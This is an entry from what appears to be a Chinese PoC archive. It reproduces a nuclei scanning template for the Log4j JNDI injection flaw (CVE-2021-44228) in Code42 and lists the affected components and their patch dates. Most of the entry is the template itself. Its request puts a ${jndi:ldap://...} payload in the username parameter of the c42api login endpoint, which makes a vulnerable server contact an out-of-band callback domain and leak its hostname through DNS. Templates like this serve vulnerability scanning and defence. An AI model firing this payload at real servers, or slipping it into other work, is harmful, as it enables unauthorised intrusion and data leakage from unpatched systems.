---
title: 'code42-log4j-rce: Apache Code42 - Remote Code Execution (Apache Log4j)'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Code42
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/code42/code42-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/6z2GYZ39dTvO_JgLS8wKfMzXzewviYUC6POj49P72FaQesH67HM9pc32TG3BP0qku_K1x_gsDgkzYbQe7KWbpMzMpfnGM-q5et5M3BFrmw
references:
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/code42-log4j-rce.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/code42/code42-log4j-rce.yaml
- https://s4e.io/tools/apache-code42-remote-code-execution-vulnerability-detection-scanner
- https://mimecastsupport.zendesk.com/hc/en-us/articles/42666056513043-RELEASE-NOTIFICATION-Code42-Vulnerability-Mitigation-for-CVE-2021-44228-and-other-updates
---

# code42-log4j-rce: Apache Code42 - Remote Code Execution (Apache Log4j)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6z2GYZ39dTvO_JgLS8wKfMzXzewviYUC6POj49P72FaQesH67HM9pc32TG3BP0qku_K1x_gsDgkzYbQe7KWbpMzMpfnGM-q5et5M3BFrmw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Code42
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Multiple Code42 components are impacted by the logj4 vulnerability. Affected Code42 components include:- Code42 cloud: Updated Log4j from 2.15.0 to 2.17.1 on January 26, 2022- Code42 app for Incydr Basic and Advanced and CrashPlan Cloud product plans: Updated Log4j from 2.16.0 to 2.17.1 on January 18, 2022- Code42 User Directory Sync (UDS): Updated Log4j from 2.15.0 to 2.17.1 on February 2, 2022- On-premises Code42 server: Mitigated from Log4j vulnerabilities by following these steps- On-premises Code42 app: Updated to Log4j 2.16 on December 17, 2021

## PoC

```yaml
id: code42-log4j-rce

info:
  name: Apache Code42 - Remote Code Execution (Apache Log4j)
  author: Adam Crosser
  severity: critical
  description: |
    Multiple Code42 components are impacted by the logj4 vulnerability. Affected Code42 components include:
    - Code42 cloud: Updated Log4j from 2.15.0 to 2.17.1 on January 26, 2022
    - Code42 app for Incydr Basic and Advanced and CrashPlan Cloud product plans: Updated Log4j from 2.16.0 to 2.17.1 on January 18, 2022
    - Code42 User Directory Sync (UDS): Updated Log4j from 2.15.0 to 2.17.1 on February 2, 2022
    - On-premises Code42 server: Mitigated from Log4j vulnerabilities by following these steps
    - On-premises Code42 app: Updated to Log4j 2.16 on December 17, 2021
  reference:
    - https://support.code42.com/Terms_and_conditions/Code42_customer_support_resources/Code42_response_to_industry_security_incidents
    - https://logging.apache.org/log4j/2.x/security.html
    - https://nvd.nist.gov/vuln/detail/CVE-2021-44228
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77,CWE-502
  metadata:
    max-request: 1
  tags: cve,cve2021,jndi,log4j,rce,oast,code42,kev,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'

http:
  - method: GET
    path:
      - '{{BaseURL}}/c42api/v3/LoginConfiguration?username=${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.username.{{interactsh-url}}/test}&url=https://localhost'

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

    extractors:
      - type: kval
        kval:
          - interactsh_ip

      - type: regex
        part: interactsh_request
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

      - type: regex
        part: interactsh_request
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'
# digest: 4a0a0047304502206ed32e7e17931cc5c1e81b4bc4614a46ca2472d6f90da72e8390bce3a1705db1022100f62fceace4d2f034a8cfbea368fa15f4bac066d2dcae5752eca1efac02cc43fb:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_code42-log4j-rce-apache-code42-remote-code-execution-apache-log4j.yaml`](../../pocs/2025/2025_code42-log4j-rce-apache-code42-remote-code-execution-apache-log4j.yaml)


## 参考链接

- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/code42-log4j-rce.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/code42/code42-log4j-rce.yaml
- https://s4e.io/tools/apache-code42-remote-code-execution-vulnerability-detection-scanner
- https://mimecastsupport.zendesk.com/hc/en-us/articles/42666056513043-RELEASE-NOTIFICATION-Code42-Vulnerability-Mitigation-for-CVE-2021-44228-and-other-updates
